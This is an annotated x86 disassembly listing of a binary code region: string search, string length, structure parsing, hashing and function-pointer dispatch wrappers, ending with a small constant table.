0000244a: 90                         nop
0000244b: 90                         nop
0000244c: 90                         nop
0000244d: 90                         nop
0000244e: 90                         nop
0000244f: 90                         nop
00002450: 56                         push esi
00002451: 53                         push ebx
00002452: 8b 4c 24 0c                mov ecx, dword ptr [esp + 0xc]
00002456: 8b 5c 24 10                mov ebx, dword ptr [esp + 0x10]
0000245a: 85 c9                      test ecx, ecx
0000245c: 74 42                      je 0x24a0
0000245e: 85 db                      test ebx, ebx
00002460: 74 3e                      je 0x24a0
00002462: 0f b6 33                   movzx esi, byte ptr [ebx]
00002465: 89 c8                      mov eax, ecx
00002467: 89 f2                      mov edx, esi
00002469: 84 d2                      test dl, dl
0000246b: 75 06                      jne 0x2473
0000246d: eb 2b                      jmp 0x249a
0000246f: 90                         nop
00002470: 83 c1 01                   add ecx, 1
00002473: 0f b6 01                   movzx eax, byte ptr [ecx]
00002476: 84 c0                      test al, al
00002478: 74 26                      je 0x24a0
0000247a: 89 f2                      mov edx, esi
0000247c: 38 c2                      cmp dl, al
0000247e: 75 f0                      jne 0x2470
00002480: 31 c0                      xor eax, eax
00002482: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002488: 38 14 01                   cmp byte ptr [ecx + eax], dl
0000248b: 75 e3                      jne 0x2470
0000248d: 83 c0 01                   add eax, 1
00002490: 0f b6 14 03                movzx edx, byte ptr [ebx + eax]
00002494: 84 d2                      test dl, dl
00002496: 75 f0                      jne 0x2488
00002498: 89 c8                      mov eax, ecx
0000249a: 5b                         pop ebx
0000249b: 5e                         pop esi
0000249c: c3                         ret
0000249d: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
000024a0: 31 c0                      xor eax, eax
000024a2: 5b                         pop ebx
000024a3: 5e                         pop esi
000024a4: c3                         ret
000024a5: 90                         nop
000024a6: 90                         nop
000024a7: 90                         nop
000024a8: 90                         nop
000024a9: 90                         nop
000024aa: 90                         nop
000024ab: 90                         nop
000024ac: 90                         nop
000024ad: 90                         nop
000024ae: 90                         nop
000024af: 90                         nop
000024b0: 8b 44 24 04                mov eax, dword ptr [esp + 4]
000024b4: 85 c0                      test eax, eax
000024b6: 74 08                      je 0x24c0
000024b8: e9 13 00 00 00             jmp 0x24d0   ; GAS-encoding override (exact bytes)
000024bd: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
000024c0: 31 c0                      xor eax, eax
000024c2: c3                         ret
000024c3: 90                         nop
000024c4: 90                         nop
000024c5: 90                         nop
000024c6: 90                         nop
000024c7: 90                         nop
000024c8: 90                         nop
000024c9: 90                         nop
000024ca: 90                         nop
000024cb: 90                         nop
000024cc: 90                         nop
000024cd: 90                         nop
000024ce: 90                         nop
000024cf: 90                         nop
000024d0: 66 83 38 00                cmp word ptr [eax], 0
000024d4: 74 3f                      je 0x2515
000024d6: 31 d2                      xor edx, edx
000024d8: eb 26                      jmp 0x2500
000024da: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
000024e0: 66 83 7c 50 04 00          cmp word ptr [eax + edx*2 + 4], 0
000024e6: 8d 4a 02                   lea ecx, [edx + 2]
000024e9: 74 20                      je 0x250b
000024eb: 66 83 7c 50 06 00          cmp word ptr [eax + edx*2 + 6], 0
000024f1: 8d 4a 03                   lea ecx, [edx + 3]
000024f4: 74 15                      je 0x250b
000024f6: 83 c2 04                   add edx, 4
000024f9: 66 83 3c 50 00             cmp word ptr [eax + edx*2], 0
000024fe: 74 10                      je 0x2510
00002500: 66 83 7c 50 02 00          cmp word ptr [eax + edx*2 + 2], 0
00002506: 8d 4a 01                   lea ecx, [edx + 1]
00002509: 75 d5                      jne 0x24e0
0000250b: 89 c8                      mov eax, ecx
0000250d: c3                         ret
0000250e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00002510: 89 d1                      mov ecx, edx
00002512: 89 c8                      mov eax, ecx
00002514: c3                         ret
00002515: 31 c9                      xor ecx, ecx
00002517: eb f2                      jmp 0x250b
00002519: 90                         nop
0000251a: 90                         nop
0000251b: 90                         nop
0000251c: 90                         nop
0000251d: 90                         nop
0000251e: 90                         nop
0000251f: 90                         nop
00002520: 55                         push ebp
00002521: 57                         push edi
00002522: 56                         push esi
00002523: 53                         push ebx
00002524: 83 ec 1c                   sub esp, 0x1c
00002527: 8b 6c 24 34                mov ebp, dword ptr [esp + 0x34]
0000252b: 8b 74 24 30                mov esi, dword ptr [esp + 0x30]
0000252f: c7 44 24 04 34 00 00 00    mov dword ptr [esp + 4], 0x34
00002537: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
0000253e: e8 cd f0 ff ff             call 0x1610
00002543: 8b 55 04                   mov edx, dword ptr [ebp + 4]
00002546: 89 c3                      mov ebx, eax
00002548: 8b 45 00                   mov eax, dword ptr [ebp]
0000254b: 89 53 04                   mov dword ptr [ebx + 4], edx
0000254e: 89 03                      mov dword ptr [ebx], eax
00002550: 8b 45 08                   mov eax, dword ptr [ebp + 8]
00002553: 89 43 08                   mov dword ptr [ebx + 8], eax
00002556: 8b 45 0c                   mov eax, dword ptr [ebp + 0xc]
00002559: 89 43 0c                   mov dword ptr [ebx + 0xc], eax
0000255c: 85 c0                      test eax, eax
0000255e: 0f 85 fc 00 00 00          jne 0x2660
00002564: bf 11 00 00 00             mov edi, 0x11
00002569: 01 ef                      add edi, ebp
0000256b: 8b 07                      mov eax, dword ptr [edi]
0000256d: 89 43 14                   mov dword ptr [ebx + 0x14], eax
00002570: 8b 47 04                   mov eax, dword ptr [edi + 4]
00002573: 89 43 18                   mov dword ptr [ebx + 0x18], eax
00002576: 8b 47 08                   mov eax, dword ptr [edi + 8]
00002579: 89 43 1c                   mov dword ptr [ebx + 0x1c], eax
0000257c: 85 c0                      test eax, eax
0000257e: 0f 85 b4 00 00 00          jne 0x2638
00002584: b8 0d 00 00 00             mov eax, 0xd
00002589: 01 c7                      add edi, eax
0000258b: 8b 07                      mov eax, dword ptr [edi]
0000258d: 89 43 24                   mov dword ptr [ebx + 0x24], eax
00002590: 85 c0                      test eax, eax
00002592: 75 7c                      jne 0x2610
00002594: b8 05 00 00 00             mov eax, 5
00002599: 01 c7                      add edi, eax
0000259b: 8b 07                      mov eax, dword ptr [edi]
0000259d: 89 43 2c                   mov dword ptr [ebx + 0x2c], eax
000025a0: 85 c0                      test eax, eax
000025a2: 75 34                      jne 0x25d8
000025a4: 0f b6 47 05                movzx eax, byte ptr [edi + 5]
000025a8: 89 86 28 01 00 00          mov dword ptr [esi + 0x128], eax
000025ae: 85 c0                      test eax, eax
000025b0: 74 19                      je 0x25cb
000025b2: ba 06 00 00 00             mov edx, 6
000025b7: 01 fa                      add edx, edi
000025b9: 89 44 24 04                mov dword ptr [esp + 4], eax
000025bd: 89 14 24                   mov dword ptr [esp], edx
000025c0: e8 4b f0 ff ff             call 0x1610
000025c5: 89 86 2c 01 00 00          mov dword ptr [esi + 0x12c], eax
000025cb: 83 c4 1c                   add esp, 0x1c
000025ce: 89 d8                      mov eax, ebx
000025d0: 5b                         pop ebx
000025d1: 5e                         pop esi
000025d2: 5f                         pop edi
000025d3: 5d                         pop ebp
000025d4: c3                         ret
000025d5: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
000025d8: 89 44 24 04                mov dword ptr [esp + 4], eax
000025dc: 8d 47 04                   lea eax, [edi + 4]
000025df: 89 04 24                   mov dword ptr [esp], eax
000025e2: e8 29 f0 ff ff             call 0x1610
000025e7: 8b 53 2c                   mov edx, dword ptr [ebx + 0x2c]
000025ea: 89 43 30                   mov dword ptr [ebx + 0x30], eax
000025ed: 85 d2                      test edx, edx
000025ef: 74 b3                      je 0x25a4
000025f1: 0f b6 44 17 04             movzx eax, byte ptr [edi + edx + 4]
000025f6: 83 c2 05                   add edx, 5
000025f9: 89 86 28 01 00 00          mov dword ptr [esi + 0x128], eax
000025ff: 85 c0                      test eax, eax
00002601: 75 b4                      jne 0x25b7
00002603: 83 c4 1c                   add esp, 0x1c
00002606: 89 d8                      mov eax, ebx
00002608: 5b                         pop ebx
00002609: 5e                         pop esi
0000260a: 5f                         pop edi
0000260b: 5d                         pop ebp
0000260c: c3                         ret
0000260d: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002610: 89 44 24 04                mov dword ptr [esp + 4], eax
00002614: 8d 47 04                   lea eax, [edi + 4]
00002617: 89 04 24                   mov dword ptr [esp], eax
0000261a: e8 f1 ef ff ff             call 0x1610
0000261f: 89 43 28                   mov dword ptr [ebx + 0x28], eax
00002622: 8b 43 24                   mov eax, dword ptr [ebx + 0x24]
00002625: 85 c0                      test eax, eax
00002627: 0f 84 67 ff ff ff          je 0x2594
0000262d: 83 c0 04                   add eax, 4
00002630: e9 64 ff ff ff             jmp 0x2599
00002635: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002638: 89 44 24 04                mov dword ptr [esp + 4], eax
0000263c: 8d 47 0c                   lea eax, [edi + 0xc]
0000263f: 89 04 24                   mov dword ptr [esp], eax
00002642: e8 c9 ef ff ff             call 0x1610
00002647: 89 43 20                   mov dword ptr [ebx + 0x20], eax
0000264a: 8b 43 1c                   mov eax, dword ptr [ebx + 0x1c]
0000264d: 85 c0                      test eax, eax
0000264f: 0f 84 2f ff ff ff          je 0x2584
00002655: 83 c0 0c                   add eax, 0xc
00002658: e9 2c ff ff ff             jmp 0x2589
0000265d: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002660: 89 44 24 04                mov dword ptr [esp + 4], eax
00002664: 8d 45 10                   lea eax, [ebp + 0x10]
00002667: 89 04 24                   mov dword ptr [esp], eax
0000266a: e8 a1 ef ff ff             call 0x1610
0000266f: 8b 7b 0c                   mov edi, dword ptr [ebx + 0xc]
00002672: 89 43 10                   mov dword ptr [ebx + 0x10], eax
00002675: 85 ff                      test edi, edi
00002677: 0f 84 e7 fe ff ff          je 0x2564
0000267d: 83 c7 10                   add edi, 0x10
00002680: e9 e4 fe ff ff             jmp 0x2569
00002685: 90                         nop
00002686: 90                         nop
00002687: 90                         nop
00002688: 90                         nop
00002689: 90                         nop
0000268a: 90                         nop
0000268b: 90                         nop
0000268c: 90                         nop
0000268d: 90                         nop
0000268e: 90                         nop
0000268f: 90                         nop
00002690: 0f be 44 24 08             movsx eax, byte ptr [esp + 8]
00002695: 03 44 24 04                add eax, dword ptr [esp + 4]
00002699: 89 c2                      mov edx, eax
0000269b: c1 e8 08                   shr eax, 8
0000269e: 01 d0                      add eax, edx
000026a0: 89 c2                      mov edx, eax
000026a2: c1 e2 07                   shl edx, 7
000026a5: 31 d0                      xor eax, edx
000026a7: c3                         ret
000026a8: 90                         nop
000026a9: 90                         nop
000026aa: 90                         nop
000026ab: 90                         nop
000026ac: 90                         nop
000026ad: 90                         nop
000026ae: 90                         nop
000026af: 90                         nop
000026b0: 0f b6 44 24 08             movzx eax, byte ptr [esp + 8]
000026b5: 03 44 24 04                add eax, dword ptr [esp + 4]
000026b9: 89 c2                      mov edx, eax
000026bb: c1 e8 08                   shr eax, 8
000026be: 01 d0                      add eax, edx
000026c0: 89 c2                      mov edx, eax
000026c2: c1 e2 07                   shl edx, 7
000026c5: 31 d0                      xor eax, edx
000026c7: c3                         ret
000026c8: 90                         nop
000026c9: 90                         nop
000026ca: 90                         nop
000026cb: 90                         nop
000026cc: 90                         nop
000026cd: 90                         nop
000026ce: 90                         nop
000026cf: 90                         nop
000026d0: 53                         push ebx
000026d1: 83 ec 18                   sub esp, 0x18
000026d4: 8b 5c 24 20                mov ebx, dword ptr [esp + 0x20]
000026d8: e8 33 eb ff ff             call 0x1210
000026dd: 85 c0                      test eax, eax
000026df: 75 0c                      jne 0x26ed
000026e1: 0f b7 83 90 00 00 00       movzx eax, word ptr [ebx + 0x90]
000026e8: 66 85 c0                   test ax, ax
000026eb: 75 23                      jne 0x2710
000026ed: 8b 44 24 28                mov eax, dword ptr [esp + 0x28]
000026f1: 89 44 24 04                mov dword ptr [esp + 4], eax
000026f5: 8b 44 24 24                mov eax, dword ptr [esp + 0x24]
000026f9: 89 04 24                   mov dword ptr [esp], eax
000026fc: ff 93 8c 00 00 00          call dword ptr [ebx + 0x8c]
00002702: 83 ec 08                   sub esp, 8
00002705: 83 c4 18                   add esp, 0x18
00002708: 5b                         pop ebx
00002709: c3                         ret
0000270a: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002710: 8b 93 94 00 00 00          mov edx, dword ptr [ebx + 0x94]
00002716: 89 44 24 08                mov dword ptr [esp + 8], eax
0000271a: 8b 44 24 28                mov eax, dword ptr [esp + 0x28]
0000271e: 89 54 24 0c                mov dword ptr [esp + 0xc], edx
00002722: 89 44 24 04                mov dword ptr [esp + 4], eax
00002726: 8b 44 24 24                mov eax, dword ptr [esp + 0x24]
0000272a: 89 04 24                   mov dword ptr [esp], eax
0000272d: e8 23 d9 ff ff             call 0x55
00002732: 83 c4 18                   add esp, 0x18
00002735: 5b                         pop ebx
00002736: c3                         ret
00002737: 90                         nop
00002738: 90                         nop
00002739: 90                         nop
0000273a: 90                         nop
0000273b: 90                         nop
0000273c: 90                         nop
0000273d: 90                         nop
0000273e: 90                         nop
0000273f: 90                         nop
00002740: 53                         push ebx
00002741: 83 ec 28                   sub esp, 0x28
00002744: 8b 5c 24 30                mov ebx, dword ptr [esp + 0x30]
00002748: e8 c3 ea ff ff             call 0x1210
0000274d: 85 c0                      test eax, eax
0000274f: 75 0c                      jne 0x275d
00002751: 0f b7 83 a8 00 00 00       movzx eax, word ptr [ebx + 0xa8]
00002758: 66 85 c0                   test ax, ax
0000275b: 75 43                      jne 0x27a0
0000275d: 8b 44 24 48                mov eax, dword ptr [esp + 0x48]
00002761: 89 44 24 14                mov dword ptr [esp + 0x14], eax
00002765: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
00002769: 89 44 24 10                mov dword ptr [esp + 0x10], eax
0000276d: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
00002771: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00002775: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
00002779: 89 44 24 08                mov dword ptr [esp + 8], eax
0000277d: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
00002781: 89 44 24 04                mov dword ptr [esp + 4], eax
00002785: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
00002789: 89 04 24                   mov dword ptr [esp], eax
0000278c: ff 93 a4 00 00 00          call dword ptr [ebx + 0xa4]
00002792: 83 ec 18                   sub esp, 0x18
00002795: 83 c4 28                   add esp, 0x28
00002798: 5b                         pop ebx
00002799: c3                         ret
0000279a: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
000027a0: 8b 93 ac 00 00 00          mov edx, dword ptr [ebx + 0xac]
000027a6: 89 44 24 18                mov dword ptr [esp + 0x18], eax
000027aa: 8b 44 24 48                mov eax, dword ptr [esp + 0x48]
000027ae: 89 54 24 1c                mov dword ptr [esp + 0x1c], edx
000027b2: 89 44 24 14                mov dword ptr [esp + 0x14], eax
000027b6: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
000027ba: 89 44 24 10                mov dword ptr [esp + 0x10], eax
000027be: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
000027c2: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
000027c6: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
000027ca: 89 44 24 08                mov dword ptr [esp + 8], eax
000027ce: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
000027d2: 89 44 24 04                mov dword ptr [esp + 4], eax
000027d6: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
000027da: 89 04 24                   mov dword ptr [esp], eax
000027dd: e8 41 d8 ff ff             call 0x23
000027e2: 83 c4 28                   add esp, 0x28
000027e5: 5b                         pop ebx
000027e6: c3                         ret
000027e7: 90                         nop
000027e8: 90                         nop
000027e9: 90                         nop
000027ea: 90                         nop
000027eb: 90                         nop
000027ec: 90                         nop
000027ed: 90                         nop
000027ee: 90                         nop
000027ef: 90                         nop
000027f0: 53                         push ebx
000027f1: 83 ec 48                   sub esp, 0x48
000027f4: 8b 5c 24 50                mov ebx, dword ptr [esp + 0x50]
000027f8: e8 13 ea ff ff             call 0x1210
000027fd: 85 c0                      test eax, eax
000027ff: 75 09                      jne 0x280a
00002801: 0f b7 43 78                movzx eax, word ptr [ebx + 0x78]
00002805: 66 85 c0                   test ax, ax
00002808: 75 66                      jne 0x2870
0000280a: 8b 44 24 7c                mov eax, dword ptr [esp + 0x7c]
0000280e: 89 44 24 28                mov dword ptr [esp + 0x28], eax
00002812: 8b 44 24 78                mov eax, dword ptr [esp + 0x78]
00002816: 89 44 24 24                mov dword ptr [esp + 0x24], eax
0000281a: 8b 44 24 74                mov eax, dword ptr [esp + 0x74]
0000281e: 89 44 24 20                mov dword ptr [esp + 0x20], eax
00002822: 8b 44 24 70                mov eax, dword ptr [esp + 0x70]
00002826: 89 44 24 1c                mov dword ptr [esp + 0x1c], eax
0000282a: 8b 44 24 6c                mov eax, dword ptr [esp + 0x6c]
0000282e: 89 44 24 18                mov dword ptr [esp + 0x18], eax
00002832: 8b 44 24 68                mov eax, dword ptr [esp + 0x68]
00002836: 89 44 24 14                mov dword ptr [esp + 0x14], eax
0000283a: 8b 44 24 64                mov eax, dword ptr [esp + 0x64]
0000283e: 89 44 24 10                mov dword ptr [esp + 0x10], eax
00002842: 8b 44 24 60                mov eax, dword ptr [esp + 0x60]
00002846: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
0000284a: 8b 44 24 5c                mov eax, dword ptr [esp + 0x5c]
0000284e: 89 44 24 08                mov dword ptr [esp + 8], eax
00002852: 8b 44 24 58                mov eax, dword ptr [esp + 0x58]
00002856: 89 44 24 04                mov dword ptr [esp + 4], eax
0000285a: 8b 44 24 54                mov eax, dword ptr [esp + 0x54]
0000285e: 89 04 24                   mov dword ptr [esp], eax
00002861: ff 53 74                   call dword ptr [ebx + 0x74]
00002864: 83 ec 2c                   sub esp, 0x2c
00002867: 83 c4 48                   add esp, 0x48
0000286a: 5b                         pop ebx
0000286b: c3                         ret
0000286c: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002870: 8b 53 7c                   mov edx, dword ptr [ebx + 0x7c]
00002873: 89 44 24 2c                mov dword ptr [esp + 0x2c], eax
00002877: 8b 44 24 7c                mov eax, dword ptr [esp + 0x7c]
0000287b: 89 54 24 30                mov dword ptr [esp + 0x30], edx
0000287f: 89 44 24 28                mov dword ptr [esp + 0x28], eax
00002883: 8b 44 24 78                mov eax, dword ptr [esp + 0x78]
00002887: 89 44 24 24                mov dword ptr [esp + 0x24], eax
0000288b: 8b 44 24 74                mov eax, dword ptr [esp + 0x74]
0000288f: 89 44 24 20                mov dword ptr [esp + 0x20], eax
00002893: 8b 44 24 70                mov eax, dword ptr [esp + 0x70]
00002897: 89 44 24 1c                mov dword ptr [esp + 0x1c], eax
0000289b: 8b 44 24 6c                mov eax, dword ptr [esp + 0x6c]
0000289f: 89 44 24 18                mov dword ptr [esp + 0x18], eax
000028a3: 8b 44 24 68                mov eax, dword ptr [esp + 0x68]
000028a7: 89 44 24 14                mov dword ptr [esp + 0x14], eax
000028ab: 8b 44 24 64                mov eax, dword ptr [esp + 0x64]
000028af: 89 44 24 10                mov dword ptr [esp + 0x10], eax
000028b3: 8b 44 24 60                mov eax, dword ptr [esp + 0x60]
000028b7: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
000028bb: 8b 44 24 5c                mov eax, dword ptr [esp + 0x5c]
000028bf: 89 44 24 08                mov dword ptr [esp + 8], eax
000028c3: 8b 44 24 58                mov eax, dword ptr [esp + 0x58]
000028c7: 89 44 24 04                mov dword ptr [esp + 4], eax
000028cb: 8b 44 24 54                mov eax, dword ptr [esp + 0x54]
000028cf: 89 04 24                   mov dword ptr [esp], eax
000028d2: e8 6a d7 ff ff             call 0x41
000028d7: 83 c4 48                   add esp, 0x48
000028da: 5b                         pop ebx
000028db: c3                         ret
000028dc: 90                         nop
000028dd: 90                         nop
000028de: 90                         nop
000028df: 90                         nop
000028e0: 53                         push ebx
000028e1: 83 ec 18                   sub esp, 0x18
000028e4: 8b 5c 24 20                mov ebx, dword ptr [esp + 0x20]
000028e8: e8 23 e9 ff ff             call 0x1210
000028ed: 85 c0                      test eax, eax
000028ef: 75 0c                      jne 0x28fd
000028f1: 0f b7 83 d8 00 00 00       movzx eax, word ptr [ebx + 0xd8]
000028f8: 66 85 c0                   test ax, ax
000028fb: 75 23                      jne 0x2920
000028fd: 8b 44 24 28                mov eax, dword ptr [esp + 0x28]
00002901: 89 44 24 04                mov dword ptr [esp + 4], eax
00002905: 8b 44 24 24                mov eax, dword ptr [esp + 0x24]
00002909: 89 04 24                   mov dword ptr [esp], eax
0000290c: ff 93 d4 00 00 00          call dword ptr [ebx + 0xd4]
00002912: 83 ec 08                   sub esp, 8
00002915: 83 c4 18                   add esp, 0x18
00002918: 5b                         pop ebx
00002919: c3                         ret
0000291a: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002920: 8b 93 dc 00 00 00          mov edx, dword ptr [ebx + 0xdc]
00002926: 89 44 24 08                mov dword ptr [esp + 8], eax
0000292a: 8b 44 24 28                mov eax, dword ptr [esp + 0x28]
0000292e: 89 54 24 0c                mov dword ptr [esp + 0xc], edx
00002932: 89 44 24 04                mov dword ptr [esp + 4], eax
00002936: 8b 44 24 24                mov eax, dword ptr [esp + 0x24]
0000293a: 89 04 24                   mov dword ptr [esp], eax
0000293d: e8 1d d7 ff ff             call 0x5f
00002942: 83 c4 18                   add esp, 0x18
00002945: 5b                         pop ebx
00002946: c3                         ret
00002947: 90                         nop
00002948: 90                         nop
00002949: 90                         nop
0000294a: 90                         nop
0000294b: 90                         nop
0000294c: 90                         nop
0000294d: 90                         nop
0000294e: 90                         nop
0000294f: 90                         nop
00002950: 53                         push ebx
00002951: 83 ec 28                   sub esp, 0x28
00002954: 8b 5c 24 30                mov ebx, dword ptr [esp + 0x30]
00002958: e8 b3 e8 ff ff             call 0x1210
0000295d: 85 c0                      test eax, eax
0000295f: 75 0c                      jne 0x296d
00002961: 0f b7 83 9c 00 00 00       movzx eax, word ptr [ebx + 0x9c]
00002968: 66 85 c0                   test ax, ax
0000296b: 75 3b                      jne 0x29a8
0000296d: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
00002971: 89 44 24 10                mov dword ptr [esp + 0x10], eax
00002975: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
00002979: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
0000297d: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
00002981: 89 44 24 08                mov dword ptr [esp + 8], eax
00002985: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
00002989: 89 44 24 04                mov dword ptr [esp + 4], eax
0000298d: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
00002991: 89 04 24                   mov dword ptr [esp], eax
00002994: ff 93 98 00 00 00          call dword ptr [ebx + 0x98]
0000299a: 83 ec 14                   sub esp, 0x14
0000299d: 83 c4 28                   add esp, 0x28
000029a0: 5b                         pop ebx
000029a1: c3                         ret
000029a2: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
000029a8: 8b 93 a0 00 00 00          mov edx, dword ptr [ebx + 0xa0]
000029ae: 89 44 24 14                mov dword ptr [esp + 0x14], eax
000029b2: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
000029b6: 89 54 24 18                mov dword ptr [esp + 0x18], edx
000029ba: 89 44 24 10                mov dword ptr [esp + 0x10], eax
000029be: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
000029c2: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
000029c6: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
000029ca: 89 44 24 08                mov dword ptr [esp + 8], eax
000029ce: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
000029d2: 89 44 24 04                mov dword ptr [esp + 4], eax
000029d6: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
000029da: 89 04 24                   mov dword ptr [esp], eax
000029dd: e8 55 d6 ff ff             call 0x37
000029e2: 83 c4 28                   add esp, 0x28
000029e5: 5b                         pop ebx
000029e6: c3                         ret
000029e7: 90                         nop
000029e8: 90                         nop
000029e9: 90                         nop
000029ea: 90                         nop
000029eb: 90                         nop
000029ec: 90                         nop
000029ed: 90                         nop
000029ee: 90                         nop
000029ef: 90                         nop
000029f0: 53                         push ebx
000029f1: 83 ec 28                   sub esp, 0x28
000029f4: 8b 5c 24 30                mov ebx, dword ptr [esp + 0x30]
000029f8: e8 13 e8 ff ff             call 0x1210
000029fd: 85 c0                      test eax, eax
000029ff: 75 0c                      jne 0x2a0d
00002a01: 0f b7 83 84 00 00 00       movzx eax, word ptr [ebx + 0x84]
00002a08: 66 85 c0                   test ax, ax
00002a0b: 75 3b                      jne 0x2a48
00002a0d: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
00002a11: 89 44 24 10                mov dword ptr [esp + 0x10], eax
00002a15: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
00002a19: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00002a1d: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
00002a21: 89 44 24 08                mov dword ptr [esp + 8], eax
00002a25: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
00002a29: 89 44 24 04                mov dword ptr [esp + 4], eax
00002a2d: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
00002a31: 89 04 24                   mov dword ptr [esp], eax
00002a34: ff 93 80 00 00 00          call dword ptr [ebx + 0x80]
00002a3a: 83 ec 14                   sub esp, 0x14
00002a3d: 83 c4 28                   add esp, 0x28
00002a40: 5b                         pop ebx
00002a41: c3                         ret
00002a42: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002a48: 8b 93 88 00 00 00          mov edx, dword ptr [ebx + 0x88]
00002a4e: 89 44 24 14                mov dword ptr [esp + 0x14], eax
00002a52: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
00002a56: 89 54 24 18                mov dword ptr [esp + 0x18], edx
00002a5a: 89 44 24 10                mov dword ptr [esp + 0x10], eax
00002a5e: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
00002a62: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00002a66: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
00002a6a: 89 44 24 08                mov dword ptr [esp + 8], eax
00002a6e: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
00002a72: 89 44 24 04                mov dword ptr [esp + 4], eax
00002a76: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
00002a7a: 89 04 24                   mov dword ptr [esp], eax
00002a7d: e8 c9 d5 ff ff             call 0x4b
00002a82: 83 c4 28                   add esp, 0x28
00002a85: 5b                         pop ebx
00002a86: c3                         ret
00002a87: 90                         nop
00002a88: 90                         nop
00002a89: 90                         nop
00002a8a: 90                         nop
00002a8b: 90                         nop
00002a8c: 90                         nop
00002a8d: 90                         nop
00002a8e: 90                         nop
00002a8f: 90                         nop
00002a90: 53                         push ebx
00002a91: 83 ec 18                   sub esp, 0x18
00002a94: 8b 5c 24 20                mov ebx, dword ptr [esp + 0x20]
00002a98: e8 73 e7 ff ff             call 0x1210
00002a9d: 85 c0                      test eax, eax
00002a9f: 75 0c                      jne 0x2aad
00002aa1: 0f b7 83 e4 00 00 00       movzx eax, word ptr [ebx + 0xe4]
00002aa8: 66 85 c0                   test ax, ax
00002aab: 75 23                      jne 0x2ad0
00002aad: 8b 44 24 28                mov eax, dword ptr [esp + 0x28]
00002ab1: 89 44 24 04                mov dword ptr [esp + 4], eax
00002ab5: 8b 44 24 24                mov eax, dword ptr [esp + 0x24]
00002ab9: 89 04 24                   mov dword ptr [esp], eax
00002abc: ff 93 e0 00 00 00          call dword ptr [ebx + 0xe0]
00002ac2: 83 ec 08                   sub esp, 8
00002ac5: 83 c4 18                   add esp, 0x18
00002ac8: 5b                         pop ebx
00002ac9: c3                         ret
00002aca: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002ad0: 8b 93 e8 00 00 00          mov edx, dword ptr [ebx + 0xe8]
00002ad6: 89 44 24 08                mov dword ptr [esp + 8], eax
00002ada: 8b 44 24 28                mov eax, dword ptr [esp + 0x28]
00002ade: 89 54 24 0c                mov dword ptr [esp + 0xc], edx
00002ae2: 89 44 24 04                mov dword ptr [esp + 4], eax
00002ae6: 8b 44 24 24                mov eax, dword ptr [esp + 0x24]
00002aea: 89 04 24                   mov dword ptr [esp], eax
00002aed: e8 77 d5 ff ff             call 0x69
00002af2: 83 c4 18                   add esp, 0x18
00002af5: 5b                         pop ebx
00002af6: c3                         ret
00002af7: 90                         nop
00002af8: 90                         nop
00002af9: 90                         nop
00002afa: 90                         nop
00002afb: 90                         nop
00002afc: 90                         nop
00002afd: 90                         nop
00002afe: 90                         nop
00002aff: 90                         nop

; --- trailing constant table at 0x2b00 (16 bytes) ---
00002b00: ff ff ff ff 00 00 00 00 ff ff ff ff 00 00 00 00
